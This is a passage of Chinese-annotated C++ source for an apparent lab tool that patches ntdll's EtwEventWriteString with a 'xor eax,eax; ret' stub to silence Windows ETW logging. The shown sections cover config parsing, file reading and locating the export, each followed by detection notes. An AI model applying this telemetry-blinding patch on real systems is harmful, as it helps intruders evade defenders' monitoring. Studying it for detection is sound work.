// level_of：把配置字符串映射为 0..3 阈值；返回 -1 表示非法枚举，由配置校验按 E_ARG 拒绝。
int level_of(const char* s) {
    if (!std::strcmp(s, "DEBUG")) return 0;
    if (!std::strcmp(s, "INFO")) return 1;
    if (!std::strcmp(s, "WARN")) return 2;
    if (!std::strcmp(s, "ERROR")) return 3;
    return -1;
}
// json_escape：按 RFC 8259 转义 msg/err 中的引号、反斜杠与 C0 控制字符，输出不含外层引号。
std::string json_escape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c >= 0x20) out += static_cast<char>(c);
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
    }
    return out;
}
// utc_now_ms：生成 D02 要求的 RFC 3339 UTC 毫秒时间戳（固定带 Z，不使用本地时区）。
std::string utc_now_ms() {
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(
                  std::chrono::system_clock::now().time_since_epoch()).count();
    std::time_t sec = static_cast<std::time_t>(ms / 1000);
    std::tm utc{};
    gmtime_s(&utc, &sec);
    char b[40];
    std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday,
                  utc.tm_hour, utc.tm_min, utc.tm_sec, static_cast<long long>(ms % 1000));
    return b;
}
// win_err：把 Win32/ETW 错误码格式化为十进制文本，不依赖 FormatMessage 的本地化输出。
std::string win_err(DWORD e) {
    char b[64];
    std::snprintf(b, sizeof(b), "Win32 error %lu", static_cast<unsigned long>(e));
    return b;
}
// hex_u32：把 32 位值格式化为 0x 前缀大写十六进制，用于 RVA、保护值与状态码日志。
std::string hex_u32(DWORD v) {
    char b[24];
    std::snprintf(b, sizeof(b), "0x%08lX", static_cast<unsigned long>(v));
    return b;
}
// bytes_to_hex：把字节数组转成空格分隔的大写十六进制文本；输入指针与长度，无失败分支。
std::string bytes_to_hex(const uint8_t* p, size_t n) {
    static const char* digits = "0123456789ABCDEF";
    std::string out;
    for (size_t i = 0; i < n; ++i) {
        if (i) out += ' ';
        out += digits[p[i] >> 4];
        out += digits[p[i] & 0x0F];
    }
    return out;
}
// utf8_valid：按 RFC 3629 校验 UTF-8 字节串；拒绝截断、非法续字节、过长编码、越界与代理区码点。
bool utf8_valid(const std::string& s) {
    size_t i = 0;
    while (i < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }
        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 :
                   (c & 0xF8) == 0xF0 ? 4 : 0;
        if (!n || i + n > s.size()) return false;
        unsigned int cp = c & (0x7F >> n);
        for (size_t k = 1; k < n; ++k) {
            unsigned char d = static_cast<unsigned char>(s[i + k]);
            if ((d & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (d & 0x3F);
        }
        if ((n == 2 && cp < 0x80) || (n == 3 && cp < 0x800) ||
            (n == 4 && cp < 0x10000) || cp > 0x10FFFF ||
            (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += n;
    }
    return true;
}
// emit_log：按 D02 第 4 节向 stderr 输出单行 JSON Lines；低于阈值丢弃，写失败不影响退出码。
void emit_log(int lvl, const char* level_name, const char* event, int rc,
              const std::string& msg, const char* err = nullptr, long long bytes = -1) {
    if (lvl < g_log_level) return;
    std::string line = "{\"ts\":\"" + utc_now_ms() + "\",\"level\":\"" + level_name +
        "\",\"component\":\"" + kComponent + "\",\"event\":\"" + json_escape(event) +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + json_escape(msg.substr(0, kMaxMsgBytes)) + "\"";
    if (err) line += ",\"err\":\"" + json_escape(std::string(err).substr(0, kMaxMsgBytes)) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    std::fprintf(stderr, "%s\n", (line + "}").c_str());
    std::fflush(stderr);
}
// to_wide_utf8：把 UTF-8 文本转换为 UTF-16；空串返回 true，非法编码返回 false。
bool to_wide_utf8(const std::string& s, std::wstring& out) {
    out.clear();
    if (s.empty()) return true;
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), static_cast<int>(s.size()), nullptr, 0);
    if (n <= 0) return false;
    out.resize(static_cast<size_t>(n));
    int written = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), static_cast<int>(s.size()), &out[0], n);
    if (written != n) { out.clear(); return false; }
    return true;
}
// env_nonempty：读取环境变量，未设置或空串时返回空字符串（不覆盖已有层）。
std::string env_nonempty(const char* name) {
    const char* v = std::getenv(name);
    return (v && *v) ? std::string(v) : std::string();
}
```

条件：见卡头前提；本段另需 `stderr` 可写；`emit_log` 写失败不改变退出码，日志不含凭据、密钥与完整测试字符串。
检测/噪声：无独立行为，随主流程（配置合并、补丁与自检）触发；`emit_log` 只产生程序自产 `stderr` JSON Lines，不调用系统网络/内存 API，重定向到文件时由调用方 shell 创建与写入。

### 3. 最小严格 JSON 对象解析器

本段以 `MiniJson` 实现 RFC 8259 子集的单遍递归下降解析器，只提取顶层 `log_level`、`patch_bytes`、`test_string` 三个字符串字段，其余顶层字段计数并做完整语法校验；构造时保存配置文本引用，`parse()` 返回解析结束后是否恰好消费到文本末尾，拒绝 BOM 之外语义（BOM 由调用方先行拒绝）、重复键、非法转义、孤立代理项、过深嵌套与尾随内容。

```cpp
// EtwEventWriteString补丁.cpp 第 3/11 段：最小严格 JSON 对象解析器
// MiniJson：仅标准库的最小严格 JSON 校验器；s 为外部配置文本引用，p 为解析游标，depth 限制嵌套深度。
// bad_type 标记已知字段值非字符串（上层归 E_VERIFY），unknown_fields 只统计顶层未知键；解析失败返回 false。
struct MiniJson {
    const std::string& s;
    size_t p = 0;
    int depth = 0;
    bool bad_type = false;
    int unknown_fields = 0;
    bool has_log_level = false, has_patch_bytes = false, has_test_string = false;
    std::string log_level, patch_bytes, test_string;
    // 构造函数：保存外部配置文本引用；调用期间文本必须保持有效，不复制文本。
    explicit MiniJson(const std::string& text) : s(text) {}
    // ws：跳过 JSON 允许的空格、制表、回车与换行，不改变其他字符。
    void ws() {
        while (p < s.size() && std::isspace(static_cast<unsigned char>(s[p]))) ++p;
    }
    // lit：在游标处匹配 true/false/null 字面量；成功前移对应长度，失败不移动游标。
    bool lit(const char* v) {
        size_t n = std::strlen(v);
        if (s.compare(p, n, v) != 0) return false;
        p += n;
        return true;
    }
    // hex4：读取 4 位十六进制码元写入 out；剩余不足或遇非十六进制字符返回 false。
    bool hex4(unsigned int& out) {
        if (p + 4 > s.size()) return false;
        out = 0;
        for (int k = 0; k < 4; ++k) {
            char c = s[p++];
            int d = std::isdigit(static_cast<unsigned char>(c)) ? c - '0' :
                (c >= 'a' && c <= 'f') ? c - 'a' + 10 :
                (c >= 'A' && c <= 'F') ? c - 'A' + 10 : -1;
            if (d < 0) return false;
            out = (out << 4) | static_cast<unsigned int>(d);
        }
        return true;
    }
    // append_utf8：把已排除代理项的码点按 1–4 字节 UTF-8 编码追加到 out，无失败分支。
    static void append_utf8(std::string& o, unsigned int cp) {
        unsigned int n = cp <= 0x7F ? 1 : cp <= 0x7FF ? 2 : cp <= 0xFFFF ? 3 : 4;
        for (unsigned int k = 1; k < n; ++k)
            o += static_cast<char>(0x80 | ((cp >> (6 * (n - 1 - k))) & 0x3F));
        o += static_cast<char>((n == 1 ? 0 : (0xFF << (8 - n)) & 0xFF) | (cp >> (6 * (n - 1))));
    }
    // parse_string：解析以双引号起始的 JSON 字符串并解码转义写入 out；未闭合、控制字符或非法转义返回 false。
    bool parse_string(std::string& out) {
        if (p >= s.size() || s[p++] != '"') return false;
        out.clear();
        while (p < s.size()) {
            unsigned char c = static_cast<unsigned char>(s[p++]);
            if (c == '"') return true;
            if (c < 0x20) return false;  // 原始控制字符非法
            if (c != '\\') { out += static_cast<char>(c); continue; }
            if (p >= s.size()) return false;
            char e = s[p++];
            switch (e) {
                case '"': out += '"'; break; case '\\': out += '\\'; break;
                case '/': out += '/'; break; case 'b': out += '\b'; break;
                case 'f': out += '\f'; break; case 'n': out += '\n'; break;
                case 'r': out += '\r'; break; case 't': out += '\t'; break;
                case 'u': {
                    unsigned int cp = 0;
                    if (!hex4(cp)) return false;
                    if (cp >= 0xD800 && cp <= 0xDBFF) {
                        // 高代理后必须紧跟 \uXXXX 低代理，否则视为孤立代理拒绝。
                        if (p + 2 > s.size() || s[p] != '\\' || s[p + 1] != 'u') return false;
                        p += 2;
                        unsigned int lo = 0;
                        if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                        cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                    } else if (cp >= 0xDC00 && cp <= 0xDFFF) {
                        return false;  // 孤立低代理非法
                    }
                    append_utf8(out, cp);
                    break;
                }
                default: return false;
            }
        }
        return false;
    }
    // digits：消费至少一位十进制数字并返回是否成功，供数值词法复用。
    bool digits() {
        if (p >= s.size() || !std::isdigit(static_cast<unsigned char>(s[p]))) return false;
        while (p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]))) ++p;
        return true;
    }
    // parse_number：按 RFC 8259 校验可选负号、整数、小数与指数部分；禁止前导零，只验证语法。
    bool parse_number() {
        if (p < s.size() && s[p] == '-') ++p;
        if (p < s.size() && s[p] == '0') ++p;
        else if (!digits()) return false;
        if (p < s.size() && s[p] == '.') {
            ++p;
            if (!digits()) return false;
        }
        if (p < s.size() && (s[p] == 'e' || s[p] == 'E')) {
            ++p;
            if (p < s.size() && (s[p] == '+' || s[p] == '-')) ++p;
            if (!digits()) return false;
        }
        return true;
    }
    // parse_value：解析并校验任意 JSON 值；仅 depth==1 的顶层对象提取已知字段，拒绝重复键，depth 超限返回 false。
    bool parse_value() {
        if (++depth > kMaxJsonDepth) return false;  // 限制嵌套深度，避免栈耗尽
        ws();
        bool ok = false;
        if (p < s.size()) {
            char c = s[p];
            if (c == '{') {
                // 对象分支：局部 keys 记录已见键名以拒绝重复键；仅顶层执行字段提取与未知键计数。
                ++p; ws(); ok = true;
                std::vector<std::string> keys;
                if (p < s.size() && s[p] == '}') { ++p; }
                else for (;;) {
                    std::string key;
                    ws();
                    if (!parse_string(key) || std::find(keys.begin(), keys.end(), key) != keys.end()) {
                        ok = false; break;
                    }
                    keys.push_back(key);
                    ws();
                    if (p >= s.size() || s[p++] != ':') { ok = false; break; }
                    ws();
                    // 提取闭包：已知字段若为字符串则解码，否则置 bad_type 并继续做完整语法校验。
                    auto extract = [&](std::string& dst, bool& has) -> bool {
                        has = true;
                        if (p < s.size() && s[p] == '"') return parse_string(dst);
                        bad_type = true;
                        return parse_value();
                    };
                    if (depth == 1 && key == "log_level") {
                        if (!extract(log_level, has_log_level)) { ok = false; break; }
                    } else if (depth == 1 && key == "patch_bytes") {
                        if (!extract(patch_bytes, has_patch_bytes)) { ok = false; break; }
                    } else if (depth == 1 && key == "test_string") {
                        if (!extract(test_string, has_test_string)) { ok = false; break; }
                    } else {
                        if (depth == 1) ++unknown_fields;  // 未知字段只计数，不打印字段名与值
                        if (!parse_value()) { ok = false; break; }
                    }
                    ws();
                    if (p >= s.size()) { ok = false; break; }
                    if (s[p] == ',') { ++p; continue; }
                    if (s[p] == '}') { ++p; break; }
                    ok = false; break;
                }
            } else if (c == '[') {
                // 数组分支：只校验语法，不提取内容。
                ++p; ws(); ok = true;
                if (p < s.size() && s[p] == ']') { ++p; }
                else for (;;) {
                    if (!parse_value()) { ok = false; break; }
                    ws();
                    if (p >= s.size()) { ok = false; break; }
                    if (s[p] == ',') { ++p; continue; }
                    if (s[p] == ']') { ++p; break; }
                    ok = false; break;
                }
            } else if (c == '"') {
                std::string tmp;
                ok = parse_string(tmp);
            } else if (c == 't') {
                ok = lit("true");
            } else if (c == 'f') {
                ok = lit("false");
            } else if (c == 'n') {
                ok = lit("null");
            } else {
                ok = parse_number();
            }
        }
        --depth;
        return ok;
    }
    // parse：整个配置的入口；要求顶层为对象，解析后游标位于文本末尾，尾随内容判失败。
    bool parse() {
        ws();
        // D02 第 3.2 节要求配置顶层为 JSON 对象；数组、字符串、数字与 null 直接拒绝。
        if (p >= s.size() || s[p] != '{') return false;
        if (!parse_value()) return false;
        ws();
        return p == s.size();
    }
};
```

条件：见卡头前提；本段另需输入文本已通过大小上限与 UTF-8 校验且已拒绝 BOM；`MiniJson` 持有文本引用，调用期间文本保持有效。
检测/噪声：无独立行为，随主流程（配置合并）触发；纯内存解析，不产生文件、进程、内存保护或 ETW 事件。

### 4. 桩字节解析与命令行参数解析

本段实现 `<PATCH_BYTES>` 的十六进制解析函数 `parse_patch_hex`、`CliOptions` 参数结构与 `parse_decimal_range`、`parse_args`。`parse_patch_hex` 接受 6 位十六进制（可带空格、制表、逗号或冒号分隔），必须正好得到 3 字节并输出空格分隔的大写规范化文本；`parse_args` 只解析 `argv`，`--help`/`--selftest` 为开关，`--config`/`--log-level`/`--patch-bytes`/`--test-string`/`--hold-ms` 需要非空取值，未知参数、缺值或越界立即按 `E_ARG` 失败，不读配置文件也不加载模块。

```cpp
// EtwEventWriteString补丁.cpp 第 4/11 段：桩字节解析与命令行参数解析
// parse_patch_hex：解析 <PATCH_BYTES> 十六进制文本；必须恰好 3 字节，输出字节数组与空格分隔大写规范文本。
bool parse_patch_hex(const std::string& text, uint8_t out[kPatchLen], std::string& normalized) {
    std::vector<uint8_t> bytes;
    int hi = -1;  // 暂存高半字节；-1 表示当前等待下一个字节的高位
    for (unsigned char c : text) {
        // 允许常见的空格、制表、逗号与冒号分隔，方便按字节抄写桩序列。
        if (c == ' ' || c == '\t' || c == ',' || c == ':') continue;
        int v = -1;
        if (c >= '0' && c <= '9') v = c - '0';
        else if (c >= 'a' && c <= 'f') v = c - 'a' + 10;
        else if (c >= 'A' && c <= 'F') v = c - 'A' + 10;
        else return false;
        // 高位先缓存，低位到来后拼成一个字节；末尾奇数个十六进制字符判失败。
        if (hi < 0) { hi = v; }
        else { bytes.push_back(static_cast<uint8_t>((hi << 4) | v)); hi = -1; }
    }
    if (hi >= 0) return false;
    if (bytes.size() != kPatchLen) return false;
    for (size_t i = 0; i < kPatchLen; ++i) out[i] = bytes[i];
    normalized = bytes_to_hex(out, kPatchLen);
    return true;
}
// CliOptions：命令行参数集合；has_* 标记该层是否显式提供，供四层合并判定优先级。
struct CliOptions {
    bool help = false;
    bool selftest = false;
    bool has_config = false, has_log_level = false, has_patch_bytes = false;
    bool has_test_string = false, has_hold_ms = false;
    std::string config_path, log_level, patch_bytes, test_string;
    DWORD hold_ms = 0;
};
// parse_decimal_range：解析十进制无符号整数并检查上限；空串、非数字或越界抛 E_ARG。
DWORD parse_decimal_range(const std::string& s, DWORD maxv, const char* name) {
    if (s.empty()) throw PatchError(1, "E_ARG", std::string("empty value for ") + name);
    unsigned long long v = 0;
    for (unsigned char c : s) {
        if (c < '0' || c > '9')
            throw PatchError(1, "E_ARG", std::string("non-decimal value for ") + name);
        v = v * 10 + static_cast<unsigned long long>(c - '0');
        if (v > maxv)
            throw PatchError(1, "E_ARG", std::string("value out of range for ") + name);
    }
    return static_cast<DWORD>(v);
}
// parse_args：解析 argv；未知参数、缺值、空值或数字越界抛出 E_ARG，不读配置、不接触 ntdll。
CliOptions parse_args(int argc, char** argv) {
    CliOptions o;
    // need：读取下一个 argv 作为选项值；缺值或空串直接抛 E_ARG。
    auto need = [&](int& i, const char* name, std::string& dst) {
        if (i + 1 >= argc) throw PatchError(1, "E_ARG", std::string("missing value for ") + name);
        dst = argv[++i];
        if (dst.empty()) throw PatchError(1, "E_ARG", std::string("empty value for ") + name);
    };
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        if (a == "--help" || a == "-h") {
            o.help = true;
        } else if (a == "--selftest") {
            o.selftest = true;
        } else if (a == "--config") {
            need(i, "--config", o.config_path);
            o.has_config = true;
        } else if (a == "--log-level") {
            need(i, "--log-level", o.log_level);
            o.has_log_level = true;
        } else if (a == "--patch-bytes") {
            need(i, "--patch-bytes", o.patch_bytes);
            o.has_patch_bytes = true;
        } else if (a == "--test-string") {
            need(i, "--test-string", o.test_string);
            o.has_test_string = true;
        } else if (a == "--hold-ms") {
            std::string v;
            need(i, "--hold-ms", v);
            o.hold_ms = parse_decimal_range(v, kMaxHoldMs, "--hold-ms");
            o.has_hold_ms = true;
        } else {
            throw PatchError(1, "E_ARG", "unknown option: " + a);
        }
    }
    return o;
}
```

条件：见卡头前提；本段为纯内存参数解析，不读文件、不加载模块、不触发系统调用；`--hold-ms` 上限 60000 毫秒，`--patch-bytes` 必须恰好 3 字节。
检测/噪声：无独立行为，随主流程（配置合并或 `--help`）触发；参数错误只在进程退出前写 `fatal` 日志，不产生内存改写或事件。

### 5. Windows 文件读取辅助与上限保护

本段提供 `read_file_all`：用 `CreateFileW`/`GetFileSizeEx`/`ReadFile` 一次读入整个文件，先检查文件大小上限再分配内存，按 1 MiB 分块读取并处理短读与提前 EOF；输入为宽字符路径、上限与输出缓冲，返回 `false` 时 `err` 携带 Win32 错误码、`too_big` 标记是否因超过上限被拒。它同时服务可选 JSON 配置与磁盘 System32 `ntdll.dll` 读取，拒绝访问与不存在由调用方按各自语境归类。

```cpp
// EtwEventWriteString补丁.cpp 第 5/11 段：Windows 文件读取辅助与上限保护
// read_file_all：读取整个文件并限制最大字节数；成功返回 true 并填充 out，失败返回 false 且写 err/too_big。
bool read_file_all(const std::wstring& path, size_t max_bytes, std::vector<uint8_t>& out,
                   DWORD& err, bool& too_big) {
    out.clear();
    err = 0;
    too_big = false;
    // 以只读共享方式打开；共享读写删避免与采集器/系统映像并发访问冲突。
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        err = GetLastError();
        return false;
    }
    // 先取文件大小，超过上限时不分配缓冲，避免被超大文件拖垮内存。
    LARGE_INTEGER size{};
    if (!GetFileSizeEx(h, &size)) {
        err = GetLastError();
        CloseHandle(h);
        return false;
    }
    if (size.QuadPart < 0 || static_cast<unsigned long long>(size.QuadPart) > max_bytes) {
        too_big = true;
        err = ERROR_FILE_TOO_LARGE;
        CloseHandle(h);
        return false;
    }
    // 按实际大小分配；0 字节文件直接返回空缓冲并视为成功读取。
    if (size.QuadPart > 0) {
        out.resize(static_cast<size_t>(size.QuadPart));
        size_t got = 0;
        while (got < out.size()) {
            // 每次最多读 1 MiB，避免单次 ReadFile 长度转换风险。
            DWORD chunk = static_cast<DWORD>(std::min<size_t>(out.size() - got, 1u << 20));
            DWORD n = 0;
            if (!ReadFile(h, out.data() + got, chunk, &n, nullptr)) {
                err = GetLastError();
                out.clear();
                CloseHandle(h);
                return false;
            }
            // 文件短于查询大小时视为读取失败，避免把不完整内容当成完整输入。
            if (n == 0) {
                err = ERROR_HANDLE_EOF;
                out.clear();
                CloseHandle(h);
                return false;
            }
            got += n;
        }
    }
    CloseHandle(h);
    return true;
}
```

条件：见卡头前提；本段另需目标路径可读或可明确返回 Windows 错误码；配置读取上限 1 MiB、磁盘 `ntdll.dll` 读取上限 64 MiB。
检测/噪声：读取配置或磁盘 `ntdll.dll` 会产生文件打开/读取审计（取决于主机审计配置），不修改文件、不映射可写节、不产生 ETW 写入；只读打开 `System32\ntdll.dll` 为系统常见访问。

### 6. 四层配置读取、合并与校验

本段实现 `Config` 结构与 `build_config`：按 `--config` > `CSKF_CONFIG` > 编译默认解析配置入口，显式路径缺失按 `E_ARG`、默认缺失记 WARN 跳过；读取 JSON 后检查 1 MiB 上限、BOM、空文件、UTF-8 与严格语法；再按“编译默认 < JSON < `CSKF_*` 环境变量 < 命令行”合并 `log_level`、`patch_bytes`、`test_string`；最终校验日志枚举、3 字节桩、测试字符串长度/UTF-8/控制字符与保持毫秒，更新全局日志阈值并写 `config.loaded` 与未知字段计数告警。任何错误抛出携带 D02 退出码与短码的 `PatchError`。

```cpp
// EtwEventWriteString补丁.cpp 第 6/11 段：四层配置读取、合并与校验
// Config：最终合并并校验后的运行配置；patch 固定 3 字节，patch_hex 为空格分隔大写规范文本。
struct Config {
    bool selftest = false;
    int log_level = 1;
    std::string log_level_name = "INFO";
    uint8_t patch[kPatchLen] = {0x31, 0xC0, 0xC3};
    std::string patch_hex = "31 C0 C3";
    std::string test_string = "cskf-lab-etw-string";
    DWORD hold_ms = 0;
};
// build_config：四层合并并校验配置；成功返回 Config，失败抛出 PatchError 供 main 写 fatal 日志。
Config build_config(const CliOptions& cli) {
    // 1) 解析配置入口：--config > CSKF_CONFIG > 编译默认；显式指定路径缺失按 E_ARG。
    std::string env_cfg = env_nonempty("CSKF_CONFIG");
    std::string cfg_path;
    bool explicit_cfg = false;
    if (cli.has_config) { cfg_path = cli.config_path; explicit_cfg = true; }
    else if (!env_cfg.empty()) { cfg_path = env_cfg; explicit_cfg = true; }
    else cfg_path = CSKF_CONFIG_DEFAULT;
    if (cfg_path.empty() || cfg_path.size() > kMaxPathChars || !utf8_valid(cfg_path))
        throw PatchError(1, "E_ARG", "config path is empty, too long or not UTF-8");
    std::wstring wcfg;
    if (!to_wide_utf8(cfg_path, wcfg))
        throw PatchError(1, "E_ARG", "config path encoding invalid");
    // 2) 读取可选 JSON 文件；默认路径不存在跳过文件层，显式路径不存在/不可读按 D02 失败。
    std::vector<uint8_t> raw;
    DWORD ferr = 0;
    bool too_big = false;
    bool loaded = read_file_all(wcfg, kMaxConfigBytes, raw, ferr, too_big);
    if (!loaded) {
        if (too_big) throw PatchError(3, "E_JSON", "config file exceeds 1 MiB");
        if (ferr == ERROR_FILE_NOT_FOUND || ferr == ERROR_PATH_NOT_FOUND) {
            if (explicit_cfg) throw PatchError(1, "E_ARG", "explicit config file not found");
            emit_log(kLogWarn, "WARN", "config.default_missing", 0,
                     "default config missing; using defaults, environment and CLI");
        } else if (ferr == ERROR_ACCESS_DENIED) {
            throw PatchError(4, "E_PERM", "config file access denied");
        } else {
            throw PatchError(2, "E_INTERNAL", "config read failed: " + win_err(ferr));
        }
        raw.clear();
    }
    // 3) 校验 JSON 字节：大于 1 MiB、BOM、空文件、非 UTF-8、语法错误归 E_JSON；类型错误归 E_VERIFY。
    std::string j_log, j_patch, j_test;
    bool j_has_log = false, j_has_patch = false, j_has_test = false, json_loaded = false;
    int unknown_fields = 0;
    if (loaded) {
        if (raw.size() > kMaxConfigBytes) throw PatchError(3, "E_JSON", "config file exceeds 1 MiB");
        if (raw.size() >= 3 && raw[0] == 0xEF && raw[1] == 0xBB && raw[2] == 0xBF)
            throw PatchError(3, "E_JSON", "config must not contain UTF-8 BOM");
        if (raw.empty()) throw PatchError(3, "E_JSON", "config file is empty");
        std::string text(raw.begin(), raw.end());
        if (!utf8_valid(text)) throw PatchError(3, "E_JSON", "config is not valid UTF-8");
        MiniJson parser(text);
        if (!parser.parse()) throw PatchError(3, "E_JSON", "config JSON syntax error");
        if (parser.bad_type) throw PatchError(3, "E_VERIFY", "config field type must be string");
        json_loaded = true;
        unknown_fields = parser.unknown_fields;
        if (parser.has_log_level) { j_log = parser.log_level; j_has_log = true; }
        if (parser.has_patch_bytes) { j_patch = parser.patch_bytes; j_has_patch = true; }
        if (parser.has_test_string) { j_test = parser.test_string; j_has_test = true; }
    }
    // 4) 合并：编译默认 < JSON < CSKF_* 环境变量（非空才生效）< 命令行显式值。
    std::string log_name = CSKF_LOG_LEVEL_DEFAULT;
    std::string patch_text = CSKF_PATCH_BYTES_DEFAULT;
    std::string test_text = CSKF_TEST_STRING_DEFAULT;
    if (j_has_log) log_name = j_log;
    if (j_has_patch) patch_text = j_patch;
    if (j_has_test) test_text = j_test;
    std::string env_log = env_nonempty("CSKF_LOG_LEVEL");
    std::string env_patch = env_nonempty("CSKF_PATCH_BYTES");
    std::string env_test = env_nonempty("CSKF_TEST_STRING");
    if (!env_log.empty()) log_name = env_log;
    if (!env_patch.empty()) patch_text = env_patch;
    if (!env_test.empty()) test_text = env_test;
    if (cli.has_log_level) log_name = cli.log_level;
    if (cli.has_patch_bytes) patch_text = cli.patch_bytes;
    if (cli.has_test_string) test_text = cli.test_string;
    // 5) 校验最终值：日志级别枚举、3 字节桩、测试字符串长度/UTF-8/控制字符、保持毫秒范围。
    int lv = level_of(log_name.c_str());
    if (lv < 0) throw PatchError(1, "E_ARG", "log_level must be DEBUG, INFO, WARN or ERROR");
    Config cfg;
    cfg.selftest = cli.selftest;
    cfg.log_level = lv;
    cfg.log_level_name = log_name;
    cfg.hold_ms = cli.has_hold_ms ? cli.hold_ms : 0;
    if (cfg.hold_ms > kMaxHoldMs) throw PatchError(1, "E_ARG", "hold_ms out of range 0..60000");
    uint8_t parsed_patch[kPatchLen] = {};
    std::string normalized;
    if (!parse_patch_hex(patch_text, parsed_patch, normalized))
        throw PatchError(1, "E_ARG", "patch_bytes must be exactly 3 bytes of hex (e.g. 31 C0 C3)");
    std::memcpy(cfg.patch, parsed_patch, kPatchLen);
    cfg.patch_hex = normalized;
    if (test_text.empty() || test_text.size() > kMaxTestStringBytes)
        throw PatchError(1, "E_ARG", "test_string length must be 1..256 bytes");
    if (!utf8_valid(test_text)) throw PatchError(1, "E_ARG", "test_string is not valid UTF-8");
    for (unsigned char c : test_text) {
        if (c < 0x20 || c == 0x7F)
            throw PatchError(1, "E_ARG", "test_string contains control characters");
    }
    cfg.test_string = test_text;
    // 6) 校验完成后更新日志阈值；未知 JSON 字段只记一次计数告警，不打印字段名与值。
    g_log_level = cfg.log_level;
    emit_log(kLogInfo, "INFO", "config.loaded", 0,
             "config loaded: log_level=" + cfg.log_level_name + " patch=" + cfg.patch_hex +
             " test_string_len=" + std::to_string(cfg.test_string.size()) +
             " hold_ms=" + std::to_string(cfg.hold_ms) +
             " json_loaded=" + (json_loaded ? "1" : "0") +
             " selftest=" + (cfg.selftest ? "1" : "0"));
    if (unknown_fields > 0)
        emit_log(kLogWarn, "WARN", "config.unknown", 0,
                 "ignored unknown config fields count=" + std::to_string(unknown_fields));
    return cfg;
}
```

条件：见卡头前提；本段另需配置路径可访问或可明确返回错误；`<PATCH_BYTES>` 必须为恰好 3 字节十六进制，`<TEST_STRING>` 为 1–256 字节合法 UTF-8 且无控制字符。
检测/噪声：配置读取只产生文件读取审计（若存在），`config.loaded`/`config.unknown`/`config.default_missing` 为本程序自产 `stderr` 日志；不加载模块、不改内存、不触发 ETW 事件。

### 7. 模块路径、PE 节表映射与磁盘导出表定位

本段实现磁盘 PE 解析与模块范围校验辅助：`file_bounds`/`read_u32` 做边界安全检查，`is_within_module` 用已加载模块的 DOS/NT 头确认指针落在 `SizeOfImage` 内，`module_is_system32_ntdll` 用 `GetModuleFileNameW` 与 `GetSystemDirectoryW` 比对加载路径，`rva_to_offset` 按节表把 RVA 映射为文件偏移，`find_export_in_file` 遍历导出目录名称表定位 `EtwEventWriteString` 并识别 forwarder 字符串。所有读取都先验证文件内偏移，不依赖结构体直接强转磁盘缓冲。

```cpp
// EtwEventWriteString补丁.cpp 第 7/11 段：模块路径、PE 节表映射与磁盘导出表定位
// file_bounds：检查文件内偏移 off 起 need 字节是否越界；输入偏移、需求与总长，返回布尔值。
bool file_bounds(size_t off, size_t need, size_t total) {
    return off <= total && need <= total - off;
}
// read_u32：从镜像字节缓冲指定偏移读取小端 DWORD；越界返回 false。
bool read_u32(const std::vector<uint8_t>& img, size_t off, DWORD& v) {
    if (!file_bounds(off, sizeof(DWORD), img.size())) return false;
    std::memcpy(&v, img.data() + off, sizeof(DWORD));
    return true;
}
// is_within_module：解析已加载模块 PE 头并判断 ptr 是否落在 [base, base+SizeOfImage) 内。
bool is_within_module(HMODULE mod, const void* ptr, size_t* out_size = nullptr) {
    if (!mod || !ptr) return false;
    const uint8_t* base = reinterpret_cast<const uint8_t*>(mod);
    auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(base);
    // 先核对 DOS 签名与 e_lfanew 合理范围，避免越界读取 NT 头。
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0 || dos->e_lfanew > 0x10000)
        return false;
    auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;
    if (nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return false;
    if (out_size) *out_size = nt->OptionalHeader.SizeOfImage;
    // 以 SizeOfImage 为界判断导出地址是否仍在 ntdll 映像范围内。
    ULONG_PTR lo = reinterpret_cast<ULONG_PTR>(mod);
    ULONG_PTR p = reinterpret_cast<ULONG_PTR>(ptr);
    return p >= lo && p < lo + nt->OptionalHeader.SizeOfImage;
}
// module_is_system32_ntdll：比对已加载模块完整路径与 System32\ntdll.dll（大小写不敏感）。
bool module_is_system32_ntdll(HMODULE mod) {
    wchar_t path[MAX_PATH] = {};
    DWORD n = GetModuleFileNameW(mod, path, MAX_PATH);
    if (n == 0 || n >= MAX_PATH) return false;
    wchar_t sysdir[MAX_PATH] = {};
    if (GetSystemDirectoryW(sysdir, MAX_PATH) == 0) return false;
    std::wstring expected = std::wstring(sysdir) + L"\\" + kNtdllName;
    return _wcsicmp(path, expected.c_str()) == 0;
}
// rva_to_offset：把 PE 镜像 RVA 按节表映射为文件偏移；仅接受落在原始数据范围内的 RVA。
bool rva_to_offset(const std::vector<uint8_t>& img, DWORD rva, size_t& off) {
    if (!file_bounds(0, sizeof(IMAGE_DOS_HEADER), img.size())) return false;
    IMAGE_DOS_HEADER dos{};
